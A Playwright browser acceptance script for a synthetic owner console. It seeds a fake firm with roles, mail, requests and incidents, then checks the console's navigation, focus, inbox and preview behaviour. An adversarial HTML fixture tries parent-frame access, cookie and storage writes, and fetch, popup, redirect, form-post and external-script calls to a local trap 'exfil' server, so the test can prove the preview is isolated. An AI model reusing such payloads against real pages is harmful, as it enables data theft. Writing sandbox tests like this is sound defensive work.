"""Real-browser acceptance for the synthetic owner console fixture.

Run from the repository root with
``uv run --with playwright python -m tools.acceptance.console_browser --evidence DIR``.
The fixture uses a disposable SQLite firm, a local file tree, and no provider or VM.
The verdict, each check and what the browser observed go to ``DIR/result.json``.
"""

from __future__ import annotations

import argparse
import http.server
import json
import os
import re
import socket
import tempfile
import threading
import time
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

import uvicorn

from firm_runtime.console import build_console_app
from firm_runtime.runtime import Runtime
from firm_runtime.store import OWNER, Store
from firm_runtime.workspaces import sandbox_role_id
from firm_sandbox import Config, Layout, Organization, Sandbox
from firm_sandbox.file_server import FileServer
from firm_sandbox.firm_paths import FirmDirectory
from tools.acceptance.verdict import Verdict
from tools.test_support.linux_stand_in import local_runner


class StoppedSandbox:
    """The real Sandbox of a firm that has never booted, whose file server runs the
    guest's file steps on a local tree (``local_runner``).

    Every other answer the console gets (its network view, its state) is the real
    sandbox's for a stopped firm, so a new call the console makes is answered as a real
    firm answers it rather than missing from a hand-made stand-in.
    """

    def __init__(self, sandbox: Sandbox, file_server: FileServer):
        self._sandbox = sandbox
        self.file_server = file_server

    def __getattr__(self, name):
        return getattr(self._sandbox, name)


class SyntheticControl:
    def __init__(self, runtime: Runtime):
        self.runtime = runtime
        self.calls: list[str] = []

    def stop(self, force: bool = False):
        self.calls.append("force-stop" if force else "stop")
        status = self.runtime.stop(force)
        if status["active"] and not force:
            return status
        with self.runtime.store.transaction() as db:
            db.execute("UPDATE execution_host SET infrastructure_state='stopped' WHERE singleton=1")
        return self.runtime.stop(force)

    def wake(self):
        # The host loop's part: take the owner's durable start request and start the firm.
        with self.runtime.store.transaction() as db:
            if not self.runtime.take_start_request(db):
                return
            db.execute("UPDATE execution_host SET infrastructure_state='running' WHERE singleton=1")
        self.calls.append("resume")
        self.runtime.start()

    def request_close(self):
        self.calls.append("close")


class SyntheticDecision:
    name = "browser_acceptance"

    def __init__(self, runtime: Runtime):
        self.runtime = runtime

    def grant(self, row: dict):
        with self.runtime.store.transaction() as db:
            self.runtime.requests.pending(db, row["request_id"])
            return {
                "answered": self.runtime.requests.answer(db, [row], "granted", decided_by="owner")
            }

    def deny(self, row: dict, reason: str):
        with self.runtime.store.transaction() as db:
            self.runtime.requests.pending(db, row["request_id"])
            return {
                "answered": self.runtime.requests.answer(
                    db, [row], "denied", reason, decided_by="owner"
                )
            }


def _free_port() -> int:
    with socket.socket() as sock:
        sock.bind(("127.0.0.1", 0))
        return sock.getsockname()[1]


def _start_server(app, port: int):
    server = uvicorn.Server(
        uvicorn.Config(app, host="127.0.0.1", port=port, log_level="error", lifespan="off")
    )
    thread = threading.Thread(target=server.run, daemon=True)
    thread.start()
    deadline = time.monotonic() + 10
    while not server.started and time.monotonic() < deadline:
        time.sleep(0.02)
    if not server.started:
        raise RuntimeError("console server did not start")
    return server, thread


class _TrapHandler(http.server.BaseHTTPRequestHandler):
    hits: list[str] = []

    def do_GET(self):
        type(self).hits.append(f"GET {self.path}")
        body = (
            b"document.body.dataset.externalScriptRan='yes';"
            if self.path == "/external-script"
            else b"trap"
        )
        self.send_response(200)
        self.send_header(
            "Content-Type",
            "application/javascript" if self.path.endswith("script") else "text/plain",
        )
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        type(self).hits.append(f"POST {self.path}")
        self.send_response(204)
        self.end_headers()

    def log_message(self, format, *args):
        return


def _start_trap(port: int):
    _TrapHandler.hits.clear()
    server = http.server.ThreadingHTTPServer(("127.0.0.1", port), _TrapHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, thread


def _synthetic_firm(root: Path, allowed_host: str, exfil_url: str):
    # The firm directory is made owner-only, as the runtime's own store requires.
    runtime = Runtime(Store(FirmDirectory(root, create=True)))
    founder = runtime.lifecycle.initialize(
        "browser-acceptance",
        "Synthetic browser acceptance fixture.",
        {
            "max_active": 2,
            "staffing": False,
            "founder_profile": "default",
            "profiles": {"default": {}},
        },
    )["founder"]["employee_id"]
    analyst = runtime.lifecycle.hire(
        founder,
        "analyst",
        "Synthetic analyst for UI acceptance.",
        "default",
        request_id="browser-hire-analyst",
    )["employee_id"]
    researcher = runtime.lifecycle.hire(
        analyst,
        "researcher",
        "Synthetic researcher three levels deep, named apart from its address.",
        "default",
        request_id="browser-hire-researcher",
    )["employee_id"]
    # Friendly names that differ from their address paths, as published profiles give them.
    with runtime.store.transaction() as db:
        for employee_id, name in ((analyst, "Maya Chen"), (researcher, "Sam Ortiz")):
            db.execute(
                "UPDATE roles SET public_profile=?, identity=? WHERE employee_id=?",
                (f"Public name: {name}", name, employee_id),
            )
    with runtime.store.transaction() as db:
        db.execute(
            "INSERT INTO execution_host(singleton,sandbox_root,sandbox_firm_id,sandbox_identity,"
            "infrastructure_state) "
            "VALUES(1,?,?,?,'stopped')",
            (str(root / "sandbox"), "browser-acceptance", "synthetic"),
        )
    runtime.requests.kinds["browser_acceptance"] = SyntheticDecision(runtime)
    incident_id = runtime.accounts.pause(OWNER, "profile", "default", "config")["incident_id"]
    with runtime.store.transaction() as db:
        db.execute(
            "UPDATE execution_incidents SET created_at=? WHERE incident_id=?",
            (runtime.store.clock() - 39 * 60, incident_id),
        )
        runtime.messaging.notice(
            db,
            [OWNER],
            "This immutable notice describes the same execution hold.",
            subject="Another notice about the shared hold",
            regarding={"kind": "incident", "id": incident_id},
        )
        runtime.messaging.notice(
            db,
            [analyst],
            "This notice was delivered to a role, not to the owner.",
            subject="Role notice about the shared hold",
            regarding={"kind": "incident", "id": incident_id},
        )
    runtime.messaging.send(
        analyst,
        [OWNER],
        [],
        "Read this synthetic owner mail.",
        subject="A question for the owner",
        request_id="browser-owner-mail",
    )
    runtime.messaging.send(
        analyst,
        [OWNER],
        [],
        "This synthetic update can be marked done.",
        subject="An update for the owner",
        request_id="browser-owner-update",
    )
    with runtime.store.transaction() as db:
        for index, (purpose, cause) in enumerate(
            (
                ("Grant visible test access", "owner review"),
                ("Deny visible test access", "owner review"),
            )
        ):
            runtime.requests.ask_owner(
                db,
                {"employee_id": analyst, "activation_id": None},
                "browser_acceptance",
                f"synthetic/resource-{index + 1}",
                purpose,
                cause,
            )
    work = "org/founder/analyst/work"
    benign = b"""<!doctype html><meta charset=utf-8><body><p id='result'>waiting</p>
<script>
document.querySelector('#result').textContent = 'inline script executed';
let parentBlocked = false, storageBlocked = false, cookieBlocked = false;
try { parent.document.body.dataset.parentTouched = 'yes'; } catch (_) { parentBlocked = true; }
try { localStorage.setItem('x', 'y'); } catch (_) { storageBlocked = true; }
try { document.cookie = 'preview=1'; void document.cookie; } catch (_) { cookieBlocked = true; }
document.body.dataset.parentBlocked = String(parentBlocked);
document.body.dataset.storageBlocked = String(storageBlocked);
document.body.dataset.cookieBlocked = String(cookieBlocked);
</script></body>"""
    hostile = b"""<!doctype html><meta charset=utf-8><body>
<p id='attack' data-state='loaded'>adversarial preview</p>
<script>
window.attackDone = true;
try { parent.document.body.dataset.parentTouched = 'yes'; } catch (_) {}
try { document.cookie = 'preview=1'; } catch (_) {}
try { localStorage.setItem('preview', '1'); } catch (_) {}
try { fetch('__EXFIL__/fetch-attempt'); } catch (_) {}
try { window.open('__EXFIL__/popup-attempt'); } catch (_) {}
try { top.location = '__EXFIL__/top-attempt'; } catch (_) {}
const form = document.createElement('form'); form.method = 'post';
form.action = '__EXFIL__/form-attempt';
document.body.append(form); form.submit();
</script>
<script src='__EXFIL__/external-script'></script>
<a id='external-anchor' href='__EXFIL__/anchor-attempt' target='_blank'>external link</a>
<a id='self-anchor' href='/self-navigation-target'>self navigation</a></body>"""
    hostile = hostile.replace(b"__EXFIL__", exfil_url.encode("ascii"))
    meta_refresh = b"""<!doctype html><meta charset=utf-8>
<meta http-equiv='refresh' content='1;url=/meta-refresh-target'>
<p id='meta'>meta refresh test</p>"""
    files = {
        f"{work}/inline.html": benign,
        f"{work}/adversarial.html": hostile,
        f"{work}/meta-refresh.html": meta_refresh,
        f"{work}/download.txt": b"synthetic attachment payload\n",
        f"{work}/opportunity-shortlist.md": b"""# Opportunity shortlist report

The shortlist favours service businesses with evidence of owner succession.

## Shortlist

| Opportunity | Why now | Main risk |
| --- | --- | --- |
| Customs brokerage | Licensed brokers retiring | Licence transfer |
| HVAC service firms | Recurring service contracts | Technician supply |
| Equipment dealers | Consolidating networks | Financing cycles |

## Limitations

Public evidence has not been checked against private data.

<script>document.body.dataset.markdownScriptRan = 'yes'</script>
<b id="raw-html">Raw HTML stays text.</b>
""",
    }
    file_root = root / "file-server"
    guest_root = file_root / "guest"
    config = Config(file_root, firm_id="test")
    box = StoppedSandbox(Sandbox(config), FileServer(config, local_runner(guest_root)))
    ledger = box.file_server._load()
    ledger["port"] = 445
    box.file_server._save(ledger)
    box.file_server.provision(sandbox_role_id(analyst), Organization("founder/analyst"))
    for path, content in files.items():
        (guest_root / path).write_bytes(content)
    control = SyntheticControl(runtime)
    app = build_console_app(runtime, allowed_host=allowed_host, sandbox=box, control=control)
    runtime.messaging.send(
        analyst, [OWNER], [], "The shortlist is ready to read. Limitations are in the report.",
        subject="Opportunity shortlist report delivered", attachments=[
            f"{Layout.for_role(sandbox_role_id(analyst)).drive}/{work}/opportunity-shortlist.md"
        ], request_id="browser-report")
    return runtime, analyst, app, control


def _stop_console(server, thread):
    server.should_exit = True
    thread.join(timeout=5)
    if thread.is_alive():
        raise RuntimeError("console server did not stop")


def _stop_trap(server, thread):
    server.shutdown()
    server.server_close()
    thread.join(timeout=5)
    if thread.is_alive():
        raise RuntimeError("exfiltration trap did not stop")


# Saved only with --screenshot-dir, and skipped otherwise.
DESTINATIONS = ("overview", "inbox", "team", "system", "results-reader", "results")
CHECKS = (
    *(f"{destination}_desktop_and_narrow" for destination in DESTINATIONS),
    "hash_routes_and_back_button",
    "plain_copy_and_exception_only_freshness",
    "narrow_bottom_scroll_clears_tabs",
    "first_owner_mail_failure_is_unavailable",
    "stalled_gets_timeout_without_freezing_polling_or_ages",
    "roles_titled_by_name_and_path_mentioned_by_path",
    "info_reveal_pins_fits_phone_and_closes",
    "overview_right_column_sticks_on_desktop",
    "lifecycle_cancel_restores_firm_menu_focus",
    "firm_menu_closes_like_a_menu",
    "disconnected_banner_and_disabled_actions",
    "overview_mail_line_opens_message_in_inbox",
    "owner_mail_dismiss_and_atomic_reply",
    "incident_clear_and_recovery",
    "inbox_incident_group_and_live_resolution_attribution",
    "inbox_mark_done_inline_reply_and_views",
    "include_mail_between_roles",
    "inbox_new_message_reaches_the_one_composer",
    "ages_and_times_carry_exact_time",
    "inbox_reply_focus_survives_feed_refresh",
    "send_reply_same_conversation",
    "composer_retry_replays_recorded_send",
    "denial_draft_and_focus_survive_poll",
    "grant_and_deny_visible",
    "decision_record_navigation_reveals_requested_id",
    "inbox_decision_records",
    "inbox_authors_titled_recipients_by_path",
    "inbox_header_time_on_first_line_at_390",
    "team_mandate_and_persistent_role_disclosure",
    "stopped_resume_control",
    "force_stop_dialog_confirmation",
    "force_stop_while_draining",
    "persistent_analysis_panel",
    "system_history_sections_and_attribution",
    "reader_single_disclosure_and_viewport_height",
    "result_refresh_preserves_focus_and_preview",
    "markdown_reader_and_attached_followup",
    "result_delivery_link_and_reader_back_navigation",
    "file_navigation_download",
    "isolated_inline_preview",
    "back_from_folder_file_closes_reader_and_clears_frame",
    "adversarial_preview_boundaries",
    "close_dialog_confirmation",
    "request_notice_status_outside_recent_decisions",
    "keyboard_overview_mail_line_reveals_inbox_message",
    "keyboard_inbox_reply_long_feed_focus_and_viewport",
    "reply_target_leaves_new_preserves_editor_and_viewport",
    "retained_message_timestamp_refreshes_across_midnight",
    "inbox_loaded_window_replaced_and_long_body_persists",
    "mixed_source_paging_excludes_210_dismissed_owner_messages",
    "configured_mac_diagnostics_empty_state",
    "system_disclosures_preserve_open_and_focus_on_updates",
)


def main(argv: list[str] | None = None) -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument(
        "--evidence", type=Path, required=True, help="New directory for result.json"
    )
    parser.add_argument("--screenshot", type=Path, help="Save a synthetic console screenshot")
    parser.add_argument(
        "--screenshot-dir", type=Path, help="Save all five destinations at 1440 px and 390 px"
    )
    args = parser.parse_args(argv)
    try:
        from playwright.sync_api import expect, sync_playwright
    except ImportError:
        parser.error(
            "Playwright is required for the browser acceptance; run "
            "`uv run --with playwright python -m tools.acceptance.console_browser "
            "--evidence DIR`."
        )

    with (
        Verdict(args.evidence, CHECKS) as report,
        tempfile.TemporaryDirectory(prefix="firm-console-browser-") as temp,
    ):
        root = Path(temp) / "firm"
        port = _free_port()
        exfil_port = _free_port()
        base = f"http://127.0.0.1:{port}"
        exfil_url = f"http://127.0.0.1:{exfil_port}"
        runtime, analyst, app, control = _synthetic_firm(root, f"127.0.0.1:{port}", exfil_url)
        trap_server, trap_thread = _start_trap(exfil_port)
        server, thread = _start_server(app, port)
        # What the browser saw, filled by its event handlers; saved with the verdict.
        observed: dict = {
            "external_requests": [],
            "frame_navigations": [],
            "popups": [],
            "console": [],
        }
        try:
            with sync_playwright() as playwright:
                chromium = os.environ.get("FIRM_ACCEPTANCE_CHROMIUM")
                browser = playwright.chromium.launch(
                    headless=True, executable_path=chromium or None
                )
                page = browser.new_page(
                    accept_downloads=True, viewport={"width": 1440, "height": 1000}
                )
                page.on("popup", lambda popup: observed["popups"].append(popup.url))
                page.on(
                    "console",
                    lambda message: observed["console"].append(f"{message.type}: {message.text}"),
                )
                page.on(
                    "request",
                    lambda request: (
                        observed["external_requests"].append(request.url)
                        if not request.url.startswith(base)
                        else None
                    ),
                )
                page.on(
                    "framenavigated",
                    lambda frame: (
                        observed["frame_navigations"].append(frame.url)
                        if frame != page.main_frame
                        else None
                    ),
                )
                page.goto(f"{base}/unlock/{app.state.console_key}", wait_until="networkidle")

                def screenshot_destination(destination):
                    if not args.screenshot_dir:
                        report.skip(f"{destination}_desktop_and_narrow", "No --screenshot-dir")
                        return
                    args.screenshot_dir.mkdir(parents=True, exist_ok=True)
                    for width in (1440, 390):
                        page.set_viewport_size({"width": width, "height": 1000})
                        page.evaluate("window.scrollTo(0, 0)")
                        assert page.evaluate(
                            "document.documentElement.scrollWidth <= window.innerWidth"
                        ), f"{destination} overflows at {width}px"
                        page.screenshot(
                            path=str(args.screenshot_dir / f"{destination}-{width}.png"),
                            full_page=True,
                        )
                    page.set_viewport_size({"width": 1440, "height": 1000})
                    report.check(f"{destination}_desktop_and_narrow", True)

                def navigate(destination):
                    page.locator(f'#destinations a[href="#{destination}"]').click()
                    expect(page.locator(f"#route-{destination}")).to_be_visible()
                    expect(
                        page.locator(f'#destinations a[href="#{destination}"]')
                    ).to_have_attribute("aria-current", "page")

                def assert_in_viewport(locator):
                    # is_visible() also passes for elements thousands of pixels off-screen.
                    assert locator.evaluate(
                        "node => { const r = node.getBoundingClientRect(); "
                        "return r.top >= 0 && r.bottom <= innerHeight "
                        "&& r.left >= 0 && r.right <= innerWidth; }"
                    ), locator.bounding_box()

                def control_action(action):
                    if not page.locator("#firm-menu").evaluate("node => node.open"):
                        page.locator("#firm-menu summary").click()
                    page.locator(f"#{action}-firm").click()
                    expect(page.locator("#control-dialog")).to_be_visible()
                    page.locator("#confirm-control").click()

                def refresh_overview():
                    with page.expect_response(
                        lambda response: "/api/inbox?" in response.url
                    ) as inbox_response:
                        with page.expect_response(
                            lambda response: response.url.endswith("/api/snapshot")
                        ) as snapshot_response:
                            # Dispatch refresh without moving focus from the control under test.
                            page.locator("#refresh").evaluate("node => node.click()")
                    assert snapshot_response.value.status == 200
                    assert inbox_response.value.status == 200
                    page.wait_for_load_state("networkidle")

                expect(page.locator("#route-overview")).to_be_visible()
                expect(page.locator("#mandate-text")).to_have_text(
                    "Synthetic browser acceptance fixture."
                )
                expect(page.locator('#mandate a[href="#team"]')).to_be_visible()
                assert page.locator("#mandate").evaluate(
                    "node => node.getBoundingClientRect().height"
                ) < 40, "The mandate takes more than one line on desktop"
                expect(page.locator("#decision-list")).to_contain_text("synthetic/resource-1")
                expect(page.locator("#owner-mail")).to_contain_text("A question for the owner")
                expect(page.locator("#team-now")).to_contain_text("founder")
                # A role is titled by its friendly name with its path; plain text uses the path.
                analyst_now = page.locator("#team-now li").filter(
                    has=page.locator(".role-path", has_text=re.compile(r"^founder/analyst$"))
                )
                expect(analyst_now.locator(".role-identity")).to_have_text("Maya Chen")
                expect(page.locator("#team-now .role-path").filter(
                    has_text="founder/analyst/researcher"
                )).to_have_count(1)
                founder_now = page.locator("#team-now li").first
                expect(founder_now.locator(".role-identity")).to_have_count(0)
                expect(founder_now.locator(".role-path")).to_have_text("founder")
                request_card = page.locator(".request-card").first
                expect(request_card.locator("h3")).to_contain_text("Maya Chen asks for")
                expect(request_card.locator(".role-meta").first).to_contain_text(
                    "founder/analyst · asked"
                )
                expect(page.locator("#send-recipients option").filter(
                    has_text=re.compile(r"^founder/analyst$")
                )).to_have_count(1)
                page.locator("#send-recipients").select_option(analyst)
                expect(page.locator("#send-role-name")).to_have_text("Maya Chen")
                page.locator("#send-recipients").select_option(index=0)
                expect(page.locator("#send-role-name")).to_be_hidden()
                report.check("roles_titled_by_name_and_path_mentioned_by_path", True)
                for destination in ("inbox", "results", "team", "system", "overview"):
                    navigate(destination)
                page.go_back()
                expect(page.locator("#route-system")).to_be_visible()
                page.go_forward()
                expect(page.locator("#route-overview")).to_be_visible()
                report.check("hash_routes_and_back_button", True)

                expect(page.locator("#freshness")).to_contain_text("Live · updated")
                expect(page.locator("#status-age")).to_be_hidden()
                expect(page.locator("#decisions-age")).to_be_hidden()
                expect(page.locator("#status-title")).to_have_text("Stopped")
                expect(page.locator("#status-sentence")).not_to_contain_text("Linux VM")
                for fact in ("Firm runtime", "Linux VM"):
                    expect(page.locator("#facts > div").filter(has_text=fact)).to_contain_text(
                        "Stopped"
                    )
                expect(page.locator("#firm-menu summary")).to_have_text("Firm: stopped")
                expect(page.locator("#latest-results")).to_contain_text(
                    "opportunity-shortlist.md"
                )
                expect(page.locator(".incident-card h3").first).to_have_text(
                    "Profile default has a configuration problem"
                )
                for card in page.locator("#decision-list .decision-card").all():
                    identifier = card.get_attribute("data-request-id") or card.get_attribute(
                        "data-incident-id"
                    )
                    assert identifier not in card.inner_text()
                    reveal = card.locator(".info")
                    height = card.bounding_box()["height"]
                    reveal.hover()
                    expect(reveal.locator(".info-content")).to_be_visible()
                    expect(reveal.locator(".info-content")).to_contain_text(identifier)
                    assert card.bounding_box()["height"] == height, "The reveal shifted layout"
                    page.mouse.move(0, 0)
                    expect(reveal.locator(".info-content")).to_be_hidden()
                report.check("plain_copy_and_exception_only_freshness", True)

                # The reveal pins on tap, stays inside a phone's width and closes on Escape.
                page.set_viewport_size({"width": 390, "height": 1000})
                reveal = page.locator("#decision-list .decision-card .info").first
                reveal.locator("button").click()
                expect(reveal.locator("button")).to_have_attribute("aria-expanded", "true")
                page.mouse.move(0, 0)
                expect(reveal.locator(".info-content")).to_be_visible()
                assert page.evaluate("document.documentElement.scrollWidth <= innerWidth")
                box = reveal.locator(".info-content").bounding_box()
                assert box["x"] >= 0 and box["x"] + box["width"] <= 390, box
                page.keyboard.press("Escape")
                expect(reveal.locator(".info-content")).to_be_hidden()
                expect(reveal.locator("button")).to_be_focused()
                page.set_viewport_size({"width": 1440, "height": 1000})
                report.check("info_reveal_pins_fits_phone_and_closes", True)

                page.set_viewport_size({"width": 390, "height": 1000})
                page.evaluate("window.scrollTo(0, document.documentElement.scrollHeight)")
                assert page.evaluate("""() => {
                    const footer = document.querySelector('footer').getBoundingClientRect();
                    const tabs = document.querySelector('#destinations').getBoundingClientRect();
                    return footer.top >= 0 && footer.bottom <= tabs.top
                        && window.scrollY + window.innerHeight >=
                           document.documentElement.scrollHeight - 1;
                }"""), "Footer is obscured by the bottom tabs at maximum scroll"
                page.set_viewport_size({"width": 1440, "height": 1000})
                page.evaluate("window.scrollTo(0, 0)")
                report.check("narrow_bottom_scroll_clears_tabs", True)

                page.evaluate("window.scrollTo(0, document.documentElement.scrollHeight)")
                assert page.evaluate(
                    "window.scrollY > 0 && Math.abs(document.querySelector('.overview-secondary')"
                    ".getBoundingClientRect().top - 16) < 2"
                ), "The Overview's right column does not stay in view on desktop"
                page.evaluate("window.scrollTo(0, 0)")
                report.check("overview_right_column_sticks_on_desktop", True)

                screenshot_destination("overview")

                unavailable = browser.new_page()
                unavailable.route("**/api/inbox?**", lambda route: route.abort())
                unavailable.goto(
                    f"{base}/unlock/{app.state.console_key}", wait_until="networkidle"
                )
                expect(unavailable.locator("#owner-mail")).to_contain_text(
                    "Owner mail unavailable; waiting for a sample."
                )
                unavailable.unroute("**/api/inbox?**")
                expect(unavailable.locator("#owner-mail")).to_contain_text(
                    "A question for the owner", timeout=10000
                )
                unavailable.close()
                report.check("first_owner_mail_failure_is_unavailable", True)

                stalled = browser.new_page()
                snapshots = []
                held_requests = []
                stalled.on(
                    "request",
                    lambda request: snapshots.append(request.url)
                    if request.url.endswith("/api/snapshot") else None,
                )
                stalled.route(
                    "**/api/analysis/network?**", lambda route: held_requests.append(route)
                )
                stalled.goto(f"{base}/unlock/{app.state.console_key}", wait_until="load")
                expect(stalled.locator("#freshness")).to_contain_text("Live · updated")
                expect(stalled.locator("#network-age")).to_contain_text(
                    "Unavailable · no sample received", timeout=12000
                )
                assert len(snapshots) >= 3, snapshots
                expect(stalled.locator("#send-form button[type=submit]")).to_be_enabled()
                stalled.route("**/api/snapshot", lambda route: held_requests.append(route))
                # Ages must advance even when neither source sends a response.
                stalled.wait_for_timeout(3500)
                previous_age = stalled.locator("#freshness").inner_text()
                stalled.wait_for_timeout(1500)
                assert stalled.locator("#freshness").inner_text() != previous_age
                expect(stalled.locator("#banner")).to_be_visible(timeout=12000)
                expect(stalled.locator("#send-form button[type=submit]")).to_be_disabled()
                for held in held_requests:
                    held.abort()
                stalled.unroute("**/api/analysis/network?**")
                stalled.unroute("**/api/snapshot")
                expect(stalled.locator("#banner")).to_be_hidden(timeout=12000)
                expect(stalled.locator("#network-age")).to_have_text("", timeout=12000)
                stalled.close()
                report.check("stalled_gets_timeout_without_freezing_polling_or_ages", True)

                page.locator("#firm-menu summary").click()
                page.locator("#resume-firm").click()
                page.locator("#cancel-control").click()
                expect(page.locator("#firm-menu summary")).to_be_focused()
                page.locator("#firm-menu summary").click()
                page.locator("#resume-firm").click()
                page.keyboard.press("Escape")
                expect(page.locator("#firm-menu summary")).to_be_focused()
                report.check("lifecycle_cancel_restores_firm_menu_focus", True)
                page.locator("#firm-menu summary").click()
                page.locator("#stop-firm").focus()
                page.keyboard.press("Escape")
                expect(page.locator("#firm-menu")).not_to_have_attribute("open", "")
                expect(page.locator("#firm-menu summary")).to_be_focused()
                page.locator("#firm-menu summary").click()
                page.locator("#main").click(position={"x": 5, "y": 5})
                expect(page.locator("#firm-menu")).not_to_have_attribute("open", "")
                expect(page.locator("#freshness")).not_to_have_attribute("role", re.compile("."))
                report.check("firm_menu_closes_like_a_menu", True)

                page.route("**/api/snapshot", lambda route: route.abort())
                expect(page.locator("#banner")).to_contain_text(
                    "Can't reach the firm", timeout=10000
                )
                # Find controls by their purpose, independently of the implementation tag.
                mutating_controls = page.locator(
                    "#send-form button[type=submit], #firm-menu button, #confirm-control, "
                    "#decision-list .owner-controls button, "
                    "#decision-list .deny-form button[type=submit], "
                    "#decision-list .incident-card button.primary"
                )
                assert mutating_controls.count() >= 12
                for action in mutating_controls.all():
                    expect(action).to_be_disabled()
                navigate("inbox")
                expect(page.locator("#messages .reply-button").first).to_be_visible()
                for action in page.locator("#messages .reply-button").all():
                    expect(action).to_be_disabled()
                navigate("system")
                expect(page.locator("#banner")).to_be_visible()
                page.unroute("**/api/snapshot")
                expect(page.locator("#banner")).to_be_hidden(timeout=10000)
                navigate("overview")
                report.check("disconnected_banner_and_disabled_actions", True)

                # Overview lists new mail one line each; the line opens the message in the Inbox.
                expect(page.locator("#owner-mail .owner-controls")).to_have_count(0)
                page.locator("#owner-mail a.mail-line").filter(
                    has_text="An update for the owner"
                ).click()
                expect(page).to_have_url(re.compile(r"#inbox\?message="))
                owner_update = page.locator("#messages .message-card").filter(
                    has_text="This synthetic update can be marked done."
                )
                expect(owner_update).to_be_focused()
                assert_in_viewport(owner_update)
                report.check("overview_mail_line_opens_message_in_inbox", True)
                with page.expect_response(
                    lambda r: r.url.endswith("/api/messages/dismiss")
                ) as dismissed:
                    owner_update.get_by_role("button", name="Mark done").click()
                assert dismissed.value.status == 200
                expect(owner_update.locator(".badge")).to_have_text("Done")
                owner_question = page.locator("#messages .message-card").filter(
                    has_text="Read this synthetic owner mail."
                )
                owner_question.get_by_role("button", name="Reply", exact=True).click()
                expect(page.locator("#send-body")).to_be_focused()
                assert_in_viewport(page.locator("#send-body"))
                page.locator("#send-body").fill("Owner response to the synthetic question")
                page.locator("#send-form button[type=submit]").click()
                expect(page.locator("#send-status")).to_contain_text("Sent")
                navigate("overview")
                expect(page.locator("#owner-mail")).not_to_contain_text("A question for the owner")
                expect(page.locator("#owner-mail")).not_to_contain_text("An update for the owner")
                report.check("owner_mail_dismiss_and_atomic_reply", True)

                incident = page.locator("#decision-list .incident-card").filter(has_text="default")
                expect(incident).to_contain_text("Fix the entry for profile default")
                with page.expect_response(
                    lambda r: r.url.endswith("/api/incidents/clear")
                ) as cleared:
                    incident.get_by_role("button", name="Resume work", exact=True).click()
                assert cleared.value.status == 200
                expect(incident).to_have_count(0)
                expect(page.locator("#decision-list")).to_contain_text("Hold cleared at")
                report.check("incident_clear_and_recovery", True)

                navigate("inbox")
                page.locator('#inbox-views button[data-view="all"]').click()
                incident_group = page.locator(".incident-group").filter(
                    has_text="Another notice about the shared hold"
                )
                expect(incident_group).to_have_count(1)
                expect(incident_group.locator(".message-card")).to_have_count(2)
                expect(incident_group.locator(".incident-status")).to_contain_text(
                    re.compile(r"Resolved .* · cleared by you · paused \d+ min")
                )
                expect(incident_group).to_contain_text(
                    "This immutable notice describes the same execution hold."
                )
                expect(
                    incident_group.get_by_role("button", name="Reply", exact=True)
                ).to_have_count(0)
                incident_id = page.evaluate(
                    "async () => (await (await fetch('/api/incidents?recent=50')).json())"
                    ".recent.find(incident => incident.dependency === 'default').incident_id"
                )
                assert incident_id not in incident_group.locator(
                    ".conversation-heading"
                ).inner_text()
                with runtime.store.transaction() as db:
                    db.execute(
                        "UPDATE execution_incidents SET resolved_by=NULL WHERE incident_id=?",
                        (incident_id,),
                    )
                refresh_overview()
                expect(incident_group.locator(".incident-status")).not_to_contain_text("by you")
                expect(incident_group.locator(".incident-status")).to_contain_text("Resolved")
                with runtime.store.transaction() as db:
                    db.execute(
                        "UPDATE execution_incidents SET resolved_by='owner' WHERE incident_id=?",
                        (incident_id,),
                    )
                refresh_overview()
                expect(incident_group.locator(".incident-status")).to_contain_text("cleared by you")
                report.check("inbox_incident_group_and_live_resolution_attribution", True)

                runtime.messaging.send(
                    analyst,
                    [OWNER],
                    [],
                    "An Inbox update to dismiss.",
                    subject="Inbox dismissal probe",
                    request_id="browser-inbox-dismiss",
                )
                runtime.messaging.send(
                    analyst,
                    [OWNER],
                    [],
                    "An Inbox question for an inline reply.",
                    subject="Inbox reply probe",
                    request_id="browser-inbox-reply",
                )
                page.locator('#inbox-views button[data-view="new"]').click()
                inbox_update = page.locator(".message-card").filter(
                    has_text="An Inbox update to dismiss."
                )
                with page.expect_response(
                    lambda r: r.url.endswith("/api/messages/dismiss")
                ) as done:
                    inbox_update.get_by_role("button", name="Mark done", exact=True).click()
                assert done.value.status == 200
                expect(inbox_update).to_have_count(0)
                page.locator('#inbox-views button[data-view="done"]').click()
                expect(inbox_update).to_be_visible()
                expect(inbox_update.get_by_role("button", name="Mark done")).to_have_count(0)
                page.locator('#inbox-views button[data-view="new"]').click()
                inbox_question = page.locator(".message-card").filter(
                    has_text="An Inbox question for an inline reply."
                )
                inbox_question.get_by_role("button", name="Reply", exact=True).click()
                expect(inbox_question.locator("#send-form")).to_be_visible()
                page.locator("#send-body").fill("Inline response from the owner")
                page.locator("#send-body").focus()
                refresh_overview()
                expect(page.locator("#send-body")).to_have_value("Inline response from the owner")
                expect(page.locator("#send-body")).to_be_focused()
                with page.expect_response(
                    lambda r: r.url.endswith("/api/messages/reply")
                ) as replied:
                    page.locator("#send-form").get_by_role("button", name="Send reply").click()
                assert replied.value.status == 200
                expect(inbox_question).to_have_count(0)
                page.locator('#inbox-views button[data-view="done"]').click()
                expect(inbox_question).to_be_visible()
                report.check("inbox_mark_done_inline_reply_and_views", True)

                page.locator('#inbox-views button[data-view="all"]').click()
                expect(page.locator("#messages")).not_to_contain_text(
                    "This notice was delivered to a role, not to the owner."
                )
                page.locator("#include-role-mail").check()
                expect(incident_group.locator(".message-card")).to_have_count(3)
                expect(page.locator("#messages")).to_contain_text(
                    "This notice was delivered to a role, not to the owner."
                )
                report.check("include_mail_between_roles", True)
                page.evaluate("window.scrollTo(0, 0)")
                page.locator("#new-message").click()
                expect(page.locator("#send-recipients")).to_be_focused()
                assert_in_viewport(page.locator("#send-recipients"))
                expect(page.locator("#inbox-composer #send-form")).to_have_count(1)
                report.check("inbox_new_message_reaches_the_one_composer", True)
                for stamp in (page.locator("#messages .message-card time").first,
                              page.locator("#latest-results time, #owner-mail time").first):
                    expect(stamp).to_have_attribute("datetime", re.compile(r"^\d{4}-\d{2}-\d{2}T"))
                    expect(stamp).to_have_attribute("title", re.compile(r"\d"))
                report.check("ages_and_times_carry_exact_time", True)
                page.locator("#send-recipients").select_option(analyst)
                page.locator("#send-subject").fill("Browser acceptance conversation")
                page.locator("#send-body").fill("Synthetic first message")
                page.locator("#send-form button[type=submit]").click()
